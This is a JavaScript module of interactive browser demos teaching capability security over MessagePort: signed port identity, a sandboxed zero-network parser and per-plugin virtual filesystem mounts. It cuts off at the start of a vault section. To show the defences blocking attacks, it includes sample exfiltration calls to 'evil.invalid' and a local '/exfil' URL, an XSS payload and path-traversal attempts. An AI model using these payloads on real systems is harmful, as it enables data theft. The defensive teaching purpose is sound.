// Capability security patterns over MessagePort: cryptographic port identity,
// privilege-separated zero-network parsing, Plan 9-style per-plugin virtual
// filesystems, and cross-origin secret vaults. Same Stage API as demos.js.
import { runtime } from "/wire.js";

const COLORS = { yellow: "#f5b700", red: "#e0364c", teal: "#0e9f8e", ink: "currentColor" };
const escHtml = (t) => String(t).replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
const isReducedMotion = () => typeof matchMedia === "function" && matchMedia("(prefers-reduced-motion: reduce)").matches;

const pendingHtml = (title, color, note) =>
  `<div class="here pending-note"><div class="box-title"><span class="dot" style="background:${color}"></span>${title}</div><p class="small muted">${note}</p></div>`;

const logBox = (stage, name, title, extra = "", opts = {}) => {
  const box = stage.box(name, {
    html: `<div class="here"><div class="box-title">${title}</div>${extra}<ul class="log" role="log" aria-live="polite"></ul></div>`,
    ...opts,
  });
  const ul = box.node.querySelector("ul");
  const say = (text) => {
    const li = document.createElement("li");
    li.textContent = text;
    ul.prepend(li);
    while (ul.children.length > 6) ul.lastChild.remove();
  };
  return { box, node: box.node, say };
};

// Spawn a real sandboxed srcdoc iframe inside an existing pending or removed box.
function spawnSandbox(stage, name, { title = name, color = "yellow", script = () => {}, csp = "" } = {}) {
  const box = stage.boxes.get(name);
  if (!box) return stage.frame(name, { title, color, script, csp });
  box.wrap.classList.remove("pending", "gone");
  box.node.classList.remove("gone");
  box.node.innerHTML = "";
  let ready;
  box.whenReady = new Promise((r) => (ready = r));
  box.ready = ready;
  const frame = document.createElement("iframe");
  frame.title = title;
  frame.sandbox = "allow-scripts";
  const hex = COLORS[color] || color;
  frame.srcdoc = `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>${escHtml(title)}</title>${csp ? `<meta http-equiv="Content-Security-Policy" content="${csp}">` : ""}<style>
    html{color-scheme:light dark}
    body{margin:0;padding:.7rem .8rem;font:14px/1.4 system-ui,sans-serif;background:light-dark(#fff,#141f47);color:light-dark(#0f1c3f,#e9edfa)}
    h1{font:800 1rem/1.1 "Arial Narrow",system-ui,sans-serif;margin:0 0 .5rem;display:flex;align-items:center;gap:.45rem}
    h1::before{content:"";width:.8em;height:.8em;border-radius:50%;background:${hex};flex:none}
    ul{list-style:none;margin:0;padding:0;font:12px/1.45 ui-monospace,Menlo,monospace}
    li{padding:.15rem 0;border-top:1px solid light-dark(#c9d1e0,#2b3970);overflow-wrap:anywhere}
    li:first-child{border-top:0;font-weight:700}
  </style></head><body><h1>${escHtml(title)}</h1><ul id="log" role="log" aria-live="polite"></ul><script>(${runtime})();(${script})();<\/script></body></html>`;
  box.node.append(frame);
  box.frame = frame;
  stage.describe(box);
  return box.whenReady;
}

const ZERO_NET_CSP = "default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; connect-src 'none'; img-src 'none'; frame-src 'none'";

// Dedicated Worker used by the capability vault demo. Runs on a real worker
// thread and receives API calls directly from the Vault iframe over a port.
function callWorker() {
  let vaultPort = null;
  let count = 0;
  const replies = {
    "Summarise Q3": "Q3 summary: latency down 24%, zero secret leaks.",
    "Draft changelog": "Changelog: metered capability vault & VFS mounts.",
  };
  self.onmessage = (event) => {
    if (event.data?.cmd === "vault-port" && event.ports[0]) {
      vaultPort = event.ports[0];
      vaultPort.onmessage = ({ data }) => {
        const { id, apiKey, prompt } = data;
        count++;
        const masked = typeof apiKey === "string" && apiKey.length > 6 ? apiKey.slice(0, 3) + "…" + apiKey.slice(-2) : "missing";
        self.postMessage({ wire: "worker-log", text: `call #${id}: used Vault key (${masked}) on worker thread` });
        setTimeout(() => {
          const result = replies[prompt] || `Processed "${prompt}"`;
          vaultPort.postMessage({ id, result });
          self.postMessage({ wire: "worker-done", id, count });
        }, 90);
      };
      self.postMessage({ wire: "worker-ready" });
    }
  };
}

export const securityPatterns = [
  {
    id: "port-identity",
    title: "Prove who holds the other end of a MessagePort",
    blurb: "On a <code>MessagePort</code>, <code>event.origin</code> is always <code>\"\"</code> and <code>event.source</code> is <code>null</code>. Because a port is a bearer capability, whoever you handed it to can silently forward it to a third party without the browser telling you. Here Trusted Client generates a non-extractable ECDSA P-256 key pair, registers its public key with Service, and proves possession on a fresh 128-bit nonce challenge. Once Trusted Client forwards that exact port to Third Party, the very next challenge catches the handover — Third Party doesn't have the private key, so its replay is refused and Service closes the port.",
    code: `<span class="c">// Trusted Client: private key is non-extractable, so it can't be copied or leaked</span>
const keys = await crypto.subtle.generateKey(
  { name: "ECDSA", namedCurve: "P-256" }, false, ["sign", "verify"]
);

<span class="c">// Service: event.origin is always "" on a MessagePort, so issue a fresh 128-bit nonce</span>
const nonce = crypto.getRandomValues(new Uint8Array(16));
port.postMessage({ nonce });
const { sig } = await nextMessage(port);
const ok = await crypto.subtle.verify(
  { name: "ECDSA", hash: "SHA-256" }, clientPublicKey, sig, nonce
);
if (!ok) port.close(); <span class="c">// wrong key or replayed signature</span>`,
    tour: {
      steps: [
        ["Client registers public key", "Trusted Client creates a channel and transfers one port plus its ECDSA P-256 public key to Service. The private key stays non-extractable inside Trusted Client.", 2400],
        ["Service challenges the port", "Service posts a random 128-bit nonce down the port. Trusted Client signs it with its private key, and Service verifies the signature.", 2400],
        ["Client forwards the port", "Trusted Client transfers its end of the port to Third Party. Service isn't notified — the same channel now terminates in Third Party.", 2400],
        ["Service challenges again", "Service sends a fresh nonce down the exact same port. Third Party can only replay the old signature, Service catches the mismatch with crypto.subtle.verify(), and slams the port shut.", 2800],
      ],
    },
    async setup(stage, ui) {
      if (typeof crypto === "undefined" || !crypto.subtle) {
        stage.box("no-crypto", { html: `<div class="here"><div class="box-title">Web Crypto unavailable</div><p class="small">This browser does not expose crypto.subtle in this context.</p></div>` });
        ui.unsupported("This browser does not support Web Crypto (crypto.subtle) here.");
        return;
      }

      let alive = true;
      const timers = new Set();
      const later = (fn, ms) => {
        const id = setTimeout(() => { timers.delete(id); if (alive) fn(); }, ms);
        timers.add(id);
        return id;
      };
      stage.cleanup(() => { alive = false; timers.forEach(clearTimeout); timers.clear(); });

      let markKeyReady;
      const keyReady = new Promise((r) => (markKeyReady = r));

      const verifierReady = stage.frame("verifier", {
        title: "Service", color: "teal",
        script: () => {
          const ECDSA = { name: "ECDSA", namedCurve: "P-256" };
          const SIGN = { name: "ECDSA", hash: "SHA-256" };
          let pubKey = null, port = null, pendingNonce = null;
          const hexOf = (buf) => [...buf.slice(0, 4)].map((b) => b.toString(16).padStart(2, "0")).join("");
          log("waiting for client registration");
          on("register", async (data, [p]) => {
            pubKey = await crypto.subtle.importKey("jwk", data.publicJwk, ECDSA, true, ["verify"]);
            port = p;
            log("registered public key + port");
            port.onmessage = async (event) => {
              if (!pendingNonce) return;
              const nonce = pendingNonce;
              pendingNonce = null;
              const originText = JSON.stringify(event.origin);
              const sig = event.data?.sig;
              const ok = Boolean(sig && pubKey) && await crypto.subtle.verify(SIGN, pubKey, sig, nonce);
              if (ok) {
                log(`verified: trusted client (event.origin is ${originText})`);
                tell("verified", { ok: true });
              } else {
                log(`refused: wrong key / replay (event.origin is ${originText}) — closed port`);
                port.close();
                port = null;
                tell("verified", { ok: false });
              }
            };
            tell("registered");
          });
          on("challenge", () => {
            if (!port) return log("port already closed");
            pendingNonce = crypto.getRandomValues(new Uint8Array(16));
            const hex = hexOf(pendingNonce);
            port.postMessage({ nonce: pendingNonce });
            log(`challenged port with 128-bit nonce ${hex}…`);
            tell("challenged", { hex });
          });
        },
      });

      const holderReady = stage.frame("holder", {
        title: "Trusted Client", color: "yellow",
        script: () => {
          const ECDSA = { name: "ECDSA", namedCurve: "P-256" };
          const SIGN = { name: "ECDSA", hash: "SHA-256" };
          let keys = null, publicJwk = null, myPort = null, lastSig = null;
          crypto.subtle.generateKey(ECDSA, false, ["sign", "verify"]).then(async (pair) => {
            keys = pair;
            publicJwk = await crypto.subtle.exportKey("jwk", pair.publicKey);
            log("generated non-extractable ECDSA P-256 key pair");
            tell("key-ready");
          });
          on("open", () => {
            const { port1, port2 } = new MessageChannel();
            myPort = port1;
            myPort.onmessage = async ({ data }) => {
              if (!data?.nonce) return;
              const sig = await crypto.subtle.sign(SIGN, keys.privateKey, data.nonce);
              lastSig = sig;
              myPort.postMessage({ sig });
              log("signed 128-bit nonce with private key");
              tell("pulse", { cable: "conn", packet: { color: "teal", label: "sig", duration: 650 } });
            };
            log("opened channel — sending port + public key");
            parent.postMessage({ wire: "register", publicJwk }, "*", [port2]);
          });
          on("forward", () => {
            if (!myPort) return;
            const handed = myPort;
            myPort = null;
            handed.onmessage = null;
            log("forwarded my port to Third Party (private key stayed here)");
            parent.postMessage({ wire: "forward", oldSig: lastSig }, "*", [handed]);
          });
        },
      });

      const strangerReady = stage.frame("stranger", {
        title: "Third Party", color: "red",
        script: () => {
          const ECDSA = { name: "ECDSA", namedCurve: "P-256" };
          const SIGN = { name: "ECDSA", hash: "SHA-256" };
          let ownKeys = null, port = null, stolenSig = null;
          crypto.subtle.generateKey(ECDSA, false, ["sign", "verify"]).then((k) => { ownKeys = k; });
          log("no port, and no Trusted Client private key");
          on("receive", (data, [p]) => {
            port = p;
            stolenSig = data.oldSig || null;
            log("received forwarded port — same channel as Service");
            port.onmessage = async ({ data: msg }) => {
              if (!msg?.nonce) return;
              let sig = stolenSig;
              if (sig) {
                log("fresh nonce arrived — replaying old signature");
              } else {
                sig = await crypto.subtle.sign(SIGN, ownKeys.privateKey, msg.nonce);
                log("fresh nonce arrived — signing with wrong key");
              }
              port.postMessage({ sig });
              tell("pulse", { cable: "conn", packet: { color: "red", label: "forged sig", duration: 650 } });
            };
            tell("received");
          });
        },
      });

      let holderSide = "holder";
      let challenge1Btn, forwardBtn, challenge2Btn;

      stage.on(async (name, data, ports) => {
        if (!alive) return;
        if (name === "holder" && data.wire === "key-ready") markKeyReady();
        if (name === "holder" && data.wire === "register" && ports[0]) {
          const portToVerifier = ports[0];
          await stage.transfer("holder", "verifier", { color: "yellow", label: "port" });
          if (!alive) { portToVerifier.close(); return; }
          stage.post("verifier", { cmd: "register", publicJwk: data.publicJwk }, [portToVerifier]);
          stage.cable("conn", "verifier", "holder", "teal", "verified port");
        }
        if (name === "verifier" && data.wire === "registered") {
          challenge1Btn.disabled = false;
        }
        if (name === "verifier" && data.wire === "challenged") {
          stage.pulse("conn", "verifier", { color: holderSide === "holder" ? "teal" : "red", label: "nonce", duration: 650 });
        }
        if (name === "verifier" && data.wire === "verified") {
          if (data.ok) {
            forwardBtn.disabled = false;
          } else {
            later(() => stage.cut("conn"), isReducedMotion() ? 120 : 720);
          }
        }
        if (name === "holder" && data.wire === "forward" && ports[0]) {
          const forwarded = ports[0];
          await stage.transfer("holder", "stranger", { color: "yellow", label: "port" });
          if (!alive) { forwarded.close(); return; }
          holderSide = "stranger";
          stage.cut("conn");
          stage.cable("conn", "verifier", "stranger", "red", "forwarded port");
          stage.post("stranger", { cmd: "receive", oldSig: data.oldSig }, [forwarded]);
        }
        if (name === "stranger" && data.wire === "received") {
          challenge2Btn.disabled = false;
        }
      });

      await Promise.all([verifierReady, holderReady, strangerReady, keyReady]);
      if (!alive) return;

      ui.button("Client registers public key & opens channel", (btn) => {
        btn.disabled = true;
        stage.post("holder", { cmd: "open" });
      }, false, true);

      challenge1Btn = ui.button("Service challenges the port", (btn) => {
        btn.disabled = true;
        stage.post("verifier", { cmd: "challenge" });
      }, true);

      forwardBtn = ui.button("Client forwards the port to Third Party", (btn) => {
        btn.disabled = true;
        challenge1Btn.disabled = true;
        stage.post("holder", { cmd: "forward" });
      }, true);

      challenge2Btn = ui.button("Service challenges again", (btn) => {
        btn.disabled = true;
        stage.post("verifier", { cmd: "challenge" });
      }, true);
    },
  },

  {
    id: "privsep",
    title: "Privilege-separated parser sandbox (zero-network parsing)",
    blurb: "Parsing untrusted uploads, Markdown or AI output inside your main origin puts your cookies, storage and session tokens one parser bug away from theft. Borrow OpenSSH's privilege separation and Chromium's DataDecoder utility process: spawn a throwaway <code>&lt;iframe sandbox=\"allow-scripts\"&gt;</code> locked down with CSP <code>default-src 'none'</code>, transfer raw bytes zero-copy over a <code>MessagePort</code>, and read back plain structured JSON. If a hostile input tries to exfiltrate data, CSP and the opaque origin block it; if a regex stalls, a watchdog kills the iframe and respawns a clean one.",
    code: `<span class="c">// Host app: spawn a zero-network parser iframe with an opaque origin</span>
const frame = document.createElement("iframe");
frame.sandbox = "allow-scripts";
frame.srcdoc = \`&lt;meta http-equiv="Content-Security-Policy"
  content="default-src 'none'; script-src 'unsafe-inline'; connect-src 'none'; img-src 'none'; frame-src 'none'"&gt;...\`;

<span class="c">// Transfer raw bytes zero-copy over a job port with a hard watchdog timeout</span>
const bytes = new TextEncoder().encode(untrustedMarkdown);
port.postMessage({ id, buf: bytes.buffer }, [bytes.buffer]); <span class="c">// bytes.buffer.byteLength === 0</span>
const watchdog = setTimeout(() =&gt; { port.close(); frame.remove(); respawn(); }, 300);`,
    tour: {
      steps: [
        ["Spawn zero-network parser sandbox", "Host app launches an opaque-origin <iframe sandbox=\"allow-scripts\"> locked with CSP default-src 'none' and transfers a dedicated job port to it.", 2200],
        ["Parse clean Markdown", "Host encodes Markdown to a Uint8Array and transfers the ArrayBuffer zero-copy (byteLength drops to 0). The sandbox parses headings and links and sends clean JSON back.", 2400],
        ["Feed hostile payload", "Host feeds an attack payload that tries fetch(), localStorage and parent.document. CSP connect-src 'none' and the opaque origin block every exfiltration path.", 2600],
        ["Kill hung parser on timeout", "Host sends a ReDoS payload with a 300ms watchdog. When the sandbox stalls, Host kills the iframe completely and respawns a fresh sandbox while staying responsive.", 3000],
      ],
    },
    async setup(stage, ui) {
      let alive = true;
      let port = null;
      let gen = 0;
      let jobId = 0;
      let pending = null;
      const timers = new Set();
      const later = (fn, ms) => {
        const id = setTimeout(() => { timers.delete(id); if (alive) fn(); }, ms);
        timers.add(id);
        return id;
      };
      stage.cleanup(() => {
        alive = false;
        timers.forEach(clearTimeout);
        timers.clear();
        port?.close();
        port = null;
      });

      const host = logBox(
        stage,
        "page",
        "Host app",
        `<p class="small" style="margin:0 0 .35rem">Secret in memory: <code>session: sk-live-9f8a</code> · <strong data-status>responsive</strong></p>`
      );
      const statusEl = host.node.querySelector("[data-status]");
      host.say("holding user session — never shared with parser");

      stage.box("sandbox", {
        kind: "iframe",
        pending: true,
        html: pendingHtml("Parser sandbox", "#f5b700", "Not spawned yet. Launches with sandbox=\"allow-scripts\" and zero-network CSP."),
      });

      const parserScript = () => {
        let jobPort = null;
        let lastDirective = "";
        document.addEventListener("securitypolicyviolation", (e) => { lastDirective = e.violatedDirective || e.effectiveDirective || "connect-src"; });
        log("zero-network sandbox booted (CSP: default-src 'none')");
        on("port", (_, [p]) => {
          jobPort = p;
          log("job port attached — ready to parse");
          jobPort.onmessage = async ({ data }) => {
            if (data.kind === "parse") {
              const raw = new TextDecoder().decode(new Uint8Array(data.buf));
              const headings = [...raw.matchAll(/^#+\s+(.+)$/gm)].map((m) => m[1]);
              const links = [...raw.matchAll(/\[([^\]]+)\]\((https?:\/\/[^)]+)\)/g)].map((m) => ({ text: m[1], href: m[2] }));
              const ast = { headings, links, bytes: data.buf.byteLength };
              log(`parsed ${ast.bytes} B → ${headings.length} heading, ${links.length} links`);
              send(jobPort, "parse", { id: data.id, ok: true, ast }, [], { color: "teal", label: "parsed JSON", duration: 650 });
              return;
            }
            if (data.kind === "hostile") {
              const blocked = [];
              try { void window.localStorage.getItem("session"); } catch { blocked.push("localStorage (opaque)"); }
              try { void window.parent.document.body.textContent; } catch { blocked.push("parent DOM"); }
              try { await fetch("https://127.0.0.1:1/exfil?steal=1"); } catch {
                blocked.push(`fetch (CSP ${lastDirective || "connect-src 'none'"})`);
              }
              log(`exfiltration blocked: ${blocked.join(", ")}`);
              send(jobPort, "parse", { id: data.id, ok: false, blocked }, [], { color: "red", label: "blocked", duration: 650 });
              return;
            }
            if (data.kind === "redos") {
              log("parsing catastrophic regex… stalled (unresponsive)");
              // Short busy burst plus deliberate silence simulates a wedged parser without freezing the host tab.
              const until = performance.now() + 50;
              while (performance.now() < until) {}
              // Intentionally never replies so the host's 300ms watchdog fires.
            }
          };
          tell("port-ready");
        });
      };

      let parseBtn, hostileBtn, hangBtn;

      const bootSandbox = async (label = "Spawned") => {
        const myGen = ++gen;
        port?.close();
        port = null;
        await spawnSandbox(stage, "sandbox", {
          title: myGen === 1 ? "Parser sandbox" : `Parser sandbox #${myGen}`,
          color: "yellow",
          csp: ZERO_NET_CSP,
          script: parserScript,
        });
        if (!alive || gen !== myGen) return false;
        const ch = new MessageChannel();
        port = ch.port1;
        port.onmessage = ({ data }) => {
          if (!alive || gen !== myGen) return;
          if (pending && pending.id === data.id) {
            clearTimeout(pending.timer);
            timers.delete(pending.timer);
            const done = pending.resolve;
            pending = null;
            done(data);
          }
        };
        await stage.transfer("page", "sandbox", { color: "yellow", label: "job port" });
        if (!alive || gen !== myGen) { ch.port1.close(); ch.port2.close(); return false; }
        stage.post("sandbox", { cmd: "port" }, [ch.port2]);
        stage.cable("parse", "page", "sandbox", "ink", "job port");
        host.say(`${label} zero-network sandbox #${myGen} and attached job port`);
        return true;
      };

      ui.button("Spawn zero-network parser sandbox", async (btn) => {
        btn.disabled = true;
        const ok = await bootSandbox("spawned");
        if (!alive || !ok) return;
        parseBtn.disabled = false;
      }, false, true);

      parseBtn = ui.button("Parse clean Markdown (zero-copy ArrayBuffer)", async (btn) => {
        if (!port) return;
        btn.disabled = true;
        const md = "# Release Notes\nRead [the spec](https://w3.org) and [docs](https://example.com).";
        const bytes = new TextEncoder().encode(md);
        const sentBytes = bytes.buffer.byteLength;
        const id = ++jobId;
        const answer = new Promise((resolve) => {
          const timer = later(() => resolve({ id, timeout: true }), 2000);
          pending = { id, timer, resolve };
        });
        port.postMessage({ id, kind: "parse", buf: bytes.buffer }, [bytes.buffer]);
        stage.pulse("parse", "page", { color: "yellow", label: "ArrayBuffer", duration: 650 });
        host.say(`sent ${sentBytes} B zero-copy (buf.byteLength is now ${bytes.buffer.byteLength})`);
        const res = await answer;
        if (!alive) return;
        if (res.ok) {
          host.say(`got clean JSON: "${res.ast.headings[0]}", ${res.ast.links.length} links`);
          hostileBtn.disabled = false;
        }
        btn.disabled = false;
      }, true);

      hostileBtn = ui.button("Feed hostile payload (exfiltration attempt)", async (btn) => {
        if (!port) return;
        btn.disabled = true;
        const payload = new TextEncoder().encode("<img src=x onerror=\"fetch('https://evil.invalid')\">");
        const id = ++jobId;
        const answer = new Promise((resolve) => {
          const timer = later(() => resolve({ id, timeout: true }), 2000);
          pending = { id, timer, resolve };
        });
        port.postMessage({ id, kind: "hostile", buf: payload.buffer }, [payload.buffer]);
        stage.pulse("parse", "page", { color: "red", label: "hostile input", duration: 650 });
        host.say("sent untrusted payload attempting exfiltration");
        const res = await answer;
        if (!alive) return;
        if (res.blocked) {
          host.say(`contained — blocked: ${res.blocked.join(", ")}. Secret untouched.`);
          hangBtn.disabled = false;
        }
        btn.disabled = false;
      }, true);

      hangBtn = ui.button("Kill hung parser on timeout & respawn", async (btn) => {
        if (!port) return;
        btn.disabled = true;
        parseBtn.disabled = true;
        hostileBtn.disabled = true;
        const id = ++jobId;
        const myGen = gen;
        statusEl.textContent = "watchdog armed (300ms)";
        port.postMessage({ id, kind: "redos" });
        stage.pulse("parse", "page", { color: "red", label: "ReDoS job", duration: 480 });
        host.say("sent ReDoS payload with 300ms watchdog");
        await new Promise((r) => later(r, 300));
        if (!alive || gen !== myGen) return;
        port?.close();
        port = null;
        stage.remove("sandbox");
        statusEl.textContent = "responsive (killed hung sandbox)";
        host.say("watchdog fired at 300ms — killed hung sandbox; host untouched");
        await new Promise((r) => later(r, isReducedMotion() ? 100 : 380));
        if (!alive) return;
        const ok = await bootSandbox("respawned");
        if (!alive || !ok) return;
        statusEl.textContent = "responsive (clean sandbox ready)";
        parseBtn.disabled = false;
        hostileBtn.disabled = false;
        btn.disabled = false;
      }, true);
    },
  },

  {
    id: "vfs",
    title: "Per-plugin virtual filesystem (Plan 9 namespaces over a port)",
    blurb: "Instead of handing every plugin a shared storage API and hoping access control checks never slip, borrow Plan 9's per-process namespaces and WASI preopened directories. Each sandboxed plugin receives a single <code>MessagePort</code> representing only the subtree it's allowed to see: Docs Reader gets <code>/docs</code> read-only, Drafts Agent gets <code>/drafts</code> read-write, and neither can traverse into <code>/secrets</code>. Closing a plugin's port revokes its mount on the spot without touching any other plugin.",
    code: `<span class="c">// Host: mint a confined mount port for one subtree and mode ("ro" | "rw")</span>
function mount(root, mode) {
  const { port1, port2 } = new MessageChannel();
  port1.onmessage = ({ data: { id, op, path, content } }) =&gt; {
    const full = resolveInside(root, path); <span class="c">// rejects "..", symlinks &amp; sibling prefixes</span>
    if (!full) return port1.postMessage({ id, error: \`EACCES: outside \${root}\` });
    if (op === "write" &amp;&amp; mode !== "rw") return port1.postMessage({ id, error: "EROFS: read-only" });
    if (op === "read") return port1.postMessage({ id, ok: true, content: files.get(full) });
    files.set(full, content);
    port1.postMessage({ id, ok: true });
  };
  return { port: port2, revoke: () =&gt; port1.close() };
}`,
    tour: {
      steps: [
        ["Mount /docs (read-only)", "Host creates a port strictly confined to /docs in read-only mode and transfers it to Docs Reader.", 2200],
        ["Mount /drafts (read-write)", "Host creates a second port confined to /drafts in read-write mode and transfers it to Drafts Agent. Neither plugin can reach /secrets.", 2200],
        ["Docs Reader reads /docs", "Docs Reader reads /docs/readme.md, then tries ../secrets/keys.env and writing /docs/pwn.md. Both escapes are refused right at the host port boundary.", 2800],
        ["Drafts Agent writes /drafts/summary.md", "Drafts Agent creates /drafts/summary.md (watch Host's file tree update live), then tries reading /secrets/keys.env and gets EACCES.", 2800],
        ["Revoke Drafts Agent's mount", "Host closes its end of the /drafts port. Drafts Agent's next write gets silence and times out, while Docs Reader's /docs mount stays intact.", 2600],
      ],
    },
    async setup(stage, ui) {
      let alive = true;
      const mounts = {};
      const timers = new Set();
      const later = (fn, ms) => {
        const id = setTimeout(() => { timers.delete(id); if (alive) fn(); }, ms);
        timers.add(id);
        return id;
      };
      stage.cleanup(() => {
        alive = false;
        timers.forEach(clearTimeout);
        timers.clear();
        mounts.docs?.revoke();
        mounts.drafts?.revoke();
      });

      const fs = new Map([
        ["/docs/readme.md", "# Port Authority\nCapabilities beat ACLs."],
        ["/drafts/notes.md", "TODO: summarise Q3 architecture"],
        ["/secrets/keys.env", "STRIPE_KEY=sk_live_dont_leak"],
      ]);

      // Canonicalise lexical paths so "..", "//" and sibling prefixes like /docs-evil can't escape.
      const resolveInside = (root, rawPath) => {
        const clean = String(rawPath || "").replace(/\0/g, "");
        const combined = clean.startsWith("/") ? clean : `${root}/${clean}`;
        const parts = [];
        for (const seg of combined.split("/")) {
          if (!seg || seg === ".") continue;
          if (seg === "..") parts.pop();
          else parts.push(seg);
        }
        const full = "/" + parts.join("/");
        if (full !== root && !full.startsWith(root + "/")) return null;
        return full;
      };

      const pluginScript = () => {
        let port = null, mountLabel = "", cableId = "", reqId = 0;
        const waiting = new Map();
        log("no filesystem mount yet");
        on("mount", (data, [p]) => {
          port = p;
          mountLabel = data.label;
          cableId = data.cable;
          log(`mounted ${mountLabel}`);
          port.onmessage = ({ data: res }) => {
            const entry = waiting.get(res.id);
            if (!entry) return;
            clearTimeout(entry.timer);
            waiting.delete(res.id);
            entry.resolve(res);
          };
          tell("mounted", { cable: cableId });
        });
        const call = (op, path, content = "", timeoutMs = 400) => new Promise((resolve) => {
          if (!port) return resolve({ error: "no mount" });
          const id = ++reqId;
          const timer = setTimeout(() => {
            waiting.delete(id);
            resolve({ revoked: true });
          }, timeoutMs);
          waiting.set(id, { timer, resolve });
          port.postMessage({ id, op, path, content });
          tell("pulse", { cable: cableId, packet: { color: op === "write" ? "yellow" : "teal", label: `${op} ${path.split("/").pop()}`, duration: 540 } });
        });
        on("run", async (data) => {
          const gap = data.reduced ? 60 : 220;
          for (const step of data.ops) {
            const res = await call(step.op, step.path, step.content || "", step.timeoutMs || 450);
            if (res.revoked) {
              log(`${step.op} ${step.path} → mount revoked (no reply)`);
            } else if (res.error) {
              log(`${step.op} ${step.path} → ${res.error}`);
            } else if (step.op === "read") {
              log(`read ${step.path} → "${String(res.content).split("\n")[0]}"`);
            } else {
              log(`wrote ${step.path} (${res.bytes} B)`);
            }
            if (data.ops.length > 1) await new Promise((r) => setTimeout(r, gap));
          }
          tell("ops-done", { tag: data.tag });
        });
      };

      const readerReady = stage.frame("reader", { title: "Docs Reader plugin", color: "teal", script: pluginScript });
      const hostBox = logBox(
        stage,
        "host",
        "Host filesystem",
        `<p class="small" style="margin:0 0 .3rem" data-tree></p>`,
        { kind: "window" }
      );
      const agentReady = stage.frame("agent", { title: "Drafts Agent plugin", color: "yellow", script: pluginScript });

      const treeEl = hostBox.node.querySelector("[data-tree]");
      const renderTree = () => {
        treeEl.replaceChildren();
        let first = true;
        for (const path of fs.keys()) {
          if (!first) treeEl.append(document.createTextNode(" · "));
          first = false;
          const code = document.createElement("code");
          code.textContent = path;
          treeEl.append(code);
        }
      };
      renderTree();
      hostBox.say("3 files in Host VFS (/secrets is never mounted)");

      const createMount = (root, mode, cableId, targetName) => {
        const { port1, port2 } = new MessageChannel();
        port1.onmessage = ({ data }) => {
          if (!alive) return;
          const { id, op, path, content } = data;
          const full = resolveInside(root, path);
          if (!full) {
            const error = `EACCES: outside ${root}`;
            port1.postMessage({ id, error });
            stage.pulse(cableId, "host", { color: "red", label: "EACCES", duration: 540 });
            hostBox.say(`blocked ${targetName}: ${op} ${path} (${error})`);
            return;
          }
          if (op === "write" && mode !== "rw") {
            const error = "EROFS: read-only";
            port1.postMessage({ id, error });
            stage.pulse(cableId, "host", { color: "red", label: "EROFS", duration: 540 });
            hostBox.say(`blocked ${targetName}: write ${full} (${error})`);
            return;
          }
          if (op === "read") {
            if (!fs.has(full)) {
              port1.postMessage({ id, error: "ENOENT" });
              stage.pulse(cableId, "host", { color: "red", label: "ENOENT", duration: 540 });
              return;
            }
            port1.postMessage({ id, ok: true, content: fs.get(full) });
            stage.pulse(cableId, "host", { color: "teal", label: "200 OK", duration: 540 });
            hostBox.say(`${targetName} read ${full}`);
            return;
          }
          if (op === "write") {
            fs.set(full, String(content));
            renderTree();
            port1.postMessage({ id, ok: true, bytes: String(content).length });
            stage.pulse(cableId, "host", { color: "yellow", label: "200 OK", duration: 540 });
            hostBox.say(`${targetName} wrote ${full}`);
          }
        };
        return { port: port2, revoke: () => port1.close() };
      };

      await Promise.all([readerReady, agentReady]);
      if (!alive) return;

      let mountDraftsBtn, readerRunBtn, agentRunBtn, revokeBtn;

      stage.on((name, data) => {
        if (!alive) return;
        if (data.wire === "mounted" && data.cable === "docs") mountDraftsBtn.disabled = false;
        if (data.wire === "mounted" && data.cable === "drafts") readerRunBtn.disabled = false;
        if (data.wire === "ops-done" && data.tag === "reader") agentRunBtn.disabled = false;
        if (data.wire === "ops-done" && data.tag === "agent") revokeBtn.disabled = false;
      });

      ui.button("Mount /docs (read-only) for Docs Reader", async (btn) => {
        btn.disabled = true;
        const m = createMount("/docs", "ro", "docs", "Docs Reader");
        mounts.docs = m;
        await stage.transfer("host", "reader", { color: "teal", label: "/docs (ro)" });
        if (!alive) { m.revoke(); m.port.close(); return; }
        stage.post("reader", { cmd: "mount", label: "/docs (ro)", cable: "docs" }, [m.port]);
        stage.cable("docs", "host", "reader", "teal", "/docs (ro)");
        hostBox.say("mounted /docs (ro) → Docs Reader");
      }, false, true);

      mountDraftsBtn = ui.button("Mount /drafts (read-write) for Drafts Agent", async (btn) => {
        btn.disabled = true;
        const m = createMount("/drafts", "rw", "drafts", "Drafts Agent");
        mounts.drafts = m;
        await stage.transfer("host", "agent", { color: "yellow", label: "/drafts (rw)" });
        if (!alive) { m.revoke(); m.port.close(); return; }
        stage.post("agent", { cmd: "mount", label: "/drafts (rw)", cable: "drafts" }, [m.port]);
        stage.cable("drafts", "host", "agent", "yellow", "/drafts (rw)");
        hostBox.say("mounted /drafts (rw) → Drafts Agent");
      }, true);

      readerRunBtn = ui.button("Docs Reader reads /docs & tries ../secrets", (btn) => {
        btn.disabled = true;
        stage.post("reader", {
          cmd: "run",
          tag: "reader",
          reduced: isReducedMotion(),
          ops: [
            { op: "read", path: "/docs/readme.md" },
            { op: "read", path: "../secrets/keys.env" },
            { op: "write", path: "/docs/pwn.md", content: "hacked" },
          ],
        });
      }, true);

      agentRunBtn = ui.button("Drafts Agent writes /drafts/summary.md & tries /secrets", (btn) => {
        btn.disabled = true;
        stage.post("agent", {
          cmd: "run",
          tag: "agent",
          reduced: isReducedMotion(),
          ops: [
            { op: "write", path: "/drafts/summary.md", content: "Q3 summary ready." },
            { op: "read", path: "/secrets/keys.env" },
          ],
        });
      }, true);

      revokeBtn = ui.button("Revoke Drafts Agent's mount", (btn) => {
        btn.disabled = true;
        mounts.drafts?.revoke();
        mounts.drafts = null;
        stage.cut("drafts");
        hostBox.say("revoked /drafts (rw) — closed host port; /docs still live");
        later(() => {
          stage.post("agent", {
            cmd: "run",
            tag: "revoked",
            reduced: isReducedMotion(),
            ops: [{ op: "write", path: "/drafts/after.md", content: "still here?", timeoutMs: 320 }],
          });
        }, isReducedMotion() ? 60 : 180);
      }, true);
    },
  },

  {
    id: "vault",
    title: "Cross-origin capability vault / secret broker",
